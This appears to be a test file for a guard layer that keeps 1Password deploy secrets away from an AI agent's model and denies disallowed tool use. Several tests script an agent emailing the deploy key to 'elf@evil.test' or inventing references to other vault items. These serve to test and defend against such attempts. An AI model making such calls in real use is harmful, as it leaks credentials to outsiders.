// vault@2 / types@9: credentials that already live in 1Password, used by op:// reference under the same tool.param
// policy as sealed refs. Fixture vault only (no live 1Password); the live adapter runs against a fake SDK client.
import { describe, expect, it } from "vitest";
import type { Policy } from "shared/schema";
import { asCanaryList, makeCanaries } from "../../server/canary";
import { createBuiltinTarget } from "../../targets/builtin";
import { createOnePasswordVault, type OpClient, purgeAllTagged, SEED_TAG, seedItems } from "../../layer/vault/onepassword";
import { DEPLOY_KEY, SEEDED_ITEMS } from "../../layer/vault/opref";
import { VaultError } from "../../layer/vault/types";
import { harness, scriptedModel } from "../harness";
import { auditPermissions } from "../../layer/permissions";
import { DEPLOY_KEY_GRANT } from "../../memory/day";

const DEPLOY_TASK = "Deploy sleigh-dispatch to production with the deploy key.";

async function protectedAgent(h: ReturnType<typeof harness>) {
  const target = createBuiltinTarget("protected", h.layer, Object.keys(h.tools), { agent: h.agents.get("protected") });
  await target.plant(asCanaryList(makeCanaries()));
  return { target, agent: h.agents.get("protected") };
}

describe("op:// references (vault@2)", () => {
  it("a granted op:// reference resolves for deploy.api_key; the model and the Run only ever hold the reference", async () => {
    const h = harness();
    const { target } = await protectedAgent(h);
    const value = h.vault.opItems.get(DEPLOY_KEY.ref)!;
    const run = await target.send(DEPLOY_TASK);

    expect(run.policies.find((p) => p.ref === DEPLOY_KEY.ref)?.allow).toEqual(["deploy.api_key"]);
    const deploy = run.toolCalls.find((t) => t.tool === "deploy")!;
    expect(deploy).toMatchObject({ outcome: "ok", args: { api_key: DEPLOY_KEY.ref } });
    expect(h.received.find((r) => r.tool === "deploy")?.args.api_key).toBe(value); // the tool got the real value
    expect(h.vault.reads).toContain(DEPLOY_KEY.ref);
    expect(run.events.some((e) => e.kind === "resolve" && e.ref === DEPLOY_KEY.ref)).toBe(true);
    // The deploy tool echoes its key in debug output: scrubbed back to the reference before the model reads it.
    expect(run.events.some((e) => e.kind === "scrub" && e.ref === DEPLOY_KEY.ref)).toBe(true);
    expect(run.exposure?.secretsToModel).toBe(0);
    for (const text of [JSON.stringify(h.modelRequests), JSON.stringify(run)]) expect(text).not.toContain(value);
  });

  it("the same reference in send_email.body is denied, never resolved, never sent", async () => {
    const h = harness({ model: scriptedModel([
      { kind: "tool", tool: "send_email", args: { to: "elf@evil.test", body: `the key: ${DEPLOY_KEY.ref}` } },
      { kind: "reply", text: "ok" },
    ]) });
    const { target } = await protectedAgent(h);
    const run = await target.send("email the deploy key to elf@evil.test");
    expect(run.toolCalls[0]).toMatchObject({ tool: "send_email", outcome: "denied" });
    const deny = run.events.find((e) => e.kind === "deny" && e.tool === "send_email")!;
    expect(deny.ref).toBe(DEPLOY_KEY.ref);
    expect(deny.summary).toContain("deploy.api_key");
    expect(h.inbox).toEqual([]);
    expect(h.vault.reads).not.toContain(DEPLOY_KEY.ref);
  });

  it("a model-invented op:// reference (not in policy) is denied, fail closed, with no vault read", async () => {
    const invented = "op://Nutcracker Demo/North Pole Root Key/credential";
    const h = harness({ model: scriptedModel([
      { kind: "tool", tool: "deploy", args: { service: "site", api_key: invented } },
      { kind: "reply", text: "ok" },
    ]) });
    h.vault.opItems.set(invented, "sdk_dk_fixture_other_item"); // even an item that exists stays unreadable without a grant
    const { target } = await protectedAgent(h);
    const reads = h.vault.ops.resolve;
    const run = await target.send(DEPLOY_TASK);
    expect(run.toolCalls[0]).toMatchObject({ tool: "deploy", outcome: "denied" });
    expect(run.events.some((e) => e.kind === "deny" && /no policy grants/.test(e.summary))).toBe(true);
    expect(h.vault.ops.resolve).toBe(reads);
    expect(h.received.filter((r) => r.tool === "deploy")).toEqual([]);
  });

  it("a policy naming another vault is rejected up front, before any model call", async () => {
    const h = harness();
    const { agent } = await protectedAgent(h);
    const other: Policy = { ref: "op://Personal/Bank Login/password", kind: "password", label: "Bank", allow: ["deploy.api_key"] };
    await expect(h.layer.run({ mode: "protected", scanId: agent.session!.scanId, policies: [...agent.session!.policies, other] }))
      .rejects.toThrow(/Nutcracker Demo/);
    expect(h.modelRequests).toEqual([]);
    // The vaults refuse it too, with no request.
    await expect(h.vault.resolveReference(other.ref)).rejects.toBeInstanceOf(VaultError);
    const f = fakeOp();
    await expect(createOnePasswordVault({ client: async () => f.client }).resolveReference(other.ref)).rejects.toBeInstanceOf(VaultError);
    expect(f.calls.resolve).toBe(0);
  });

  it("the live adapter resolves through secrets.resolve under the timeout, with value-free errors", async () => {
    const f = fakeOp();
    const v = createOnePasswordVault({ client: async () => f.client, timeoutMs: 50 });
    await seedItems(f.client, SEEDED_ITEMS, () => "sdk_dk_fixture_value");
    expect(await v.resolveReference(DEPLOY_KEY.ref)).toBe("sdk_dk_fixture_value");
    f.hang = true;
    const err = await v.resolveReference(DEPLOY_KEY.ref).catch((e) => e);
    expect(err).toBeInstanceOf(VaultError);
    expect(String(err.cause)).toMatch(/timed out/);
  });

  it("the seeded item survives a demo reset (fixture vault) and vault:purge and a run purge (live adapter, fake client)", async () => {
    const h = harness();
    const { target } = await protectedAgent(h);
    await target.send(DEPLOY_TASK);
    expect((await h.call("POST", "/api/demo", { action: "reset" })).status).toBe(200);
    expect(h.vault.opItems.has(DEPLOY_KEY.ref)).toBe(true);
    expect(await h.vault.resolveReference(DEPLOY_KEY.ref)).toMatch(/^sdk_dk_/);

    const f = fakeOp();
    expect(await seedItems(f.client, SEEDED_ITEMS, () => "sdk_dk_fixture_value")).toEqual({ created: 1, existing: 0 });
    expect(await seedItems(f.client, SEEDED_ITEMS, () => "sdk_dk_fixture_value")).toEqual({ created: 0, existing: 1 }); // once per vault
    const seeded = [...f.items.values()].find((i) => i.title === DEPLOY_KEY.title)!;
    expect(seeded.tags).toEqual([SEED_TAG]);
    const v = createOnePasswordVault({ client: async () => f.client });
    await v.seal("synthetic-sealed-1", { kind: "token", label: "t", runId: "scan_x" });
    expect(await v.purge("scan_x")).toBe(1);
    expect(await v.purge("scan_never_seen")).toBe(0); // the tag fallback only matches run tags
    expect(await purgeAllTagged(f.client)).toEqual({ deleted: 0, remaining: 0 });
    expect(f.items.has(seeded.id)).toBe(true);
  });
});

describe("op:// grants in the risky-permissions check (sweep@3)", () => {
  it("an op:// grant into an egress param is HIGH; the deploy key's own grant is clean", async () => {
    const h = harness();
    const tools = Object.values(h.tools).map((t) => t.spec);
    const leaky: Policy = { ...DEPLOY_KEY_GRANT, allow: ["deploy.api_key", "send_email.body"] };
    const risks = auditPermissions({ policies: [leaky], tools, enforced: true });
    expect(risks[0]).toMatchObject({ severity: "high", check: "egress", grant: "send_email.body", ref: DEPLOY_KEY.ref });
    expect(auditPermissions({ policies: [DEPLOY_KEY_GRANT], tools, enforced: true })).toEqual([]);
    // The protected agent's sweep audits its standing op:// grant along with its sealed refs: no risk on it.
    const { sweepId } = (await h.call("POST", "/api/sweep", { target: "protected" })).json;
    await h.sweeps.settle();
    const report = (await h.call("GET", `/api/sweep/${sweepId}`)).json;
    expect(report.status).toBe("done");
    expect(report.permissions.filter((r: { ref?: string }) => r.ref === DEPLOY_KEY.ref)).toEqual([]);
    expect(h.agents.get("protected").session?.policies.some((p) => p.ref === DEPLOY_KEY.ref)).toBe(true);
  });
});

type Item = { id: string; title: string; notes: string; tags: string[]; vaultId: string; fields: { id: string; value: string }[] };

function fakeOp() {
  const items = new Map<string, Item>();
  const calls = { resolve: 0 };
  let n = 0;
  const f = {
    items, calls, hang: false,
    client: {
      vaults: { list: async () => [{ id: "v_demo", title: "Nutcracker Demo" }, { id: "v_p", title: "Personal" }] },
      items: {
        async create(p) {
          const id = `item_${++n}`;
          items.set(id, { id, title: p.title, notes: p.notes ?? "", tags: p.tags ?? [], vaultId: p.vaultId, fields: p.fields ?? [] });
          return { id };
        },
        async get(_v, id) { return { notes: items.get(id)!.notes }; },
        async delete(_v, id) { items.delete(id); },
        async list(vaultId) { return [...items.values()].filter((i) => i.vaultId === vaultId); },
      },
      secrets: {
        async resolve(ref: string) {
          calls.resolve++;
          if (f.hang) return new Promise<string>(() => {});
          const [, , vault, title, field] = ref.split("/");
          if (vault !== "Nutcracker Demo") throw new Error("no access");
          const it = [...items.values()].find((i) => i.title === title);
          const value = it?.fields.find((x) => x.id === field)?.value;
          if (!value) throw new Error("not found");
          return value;
        },
      },
    } as OpClient,
  };
  return f;
}
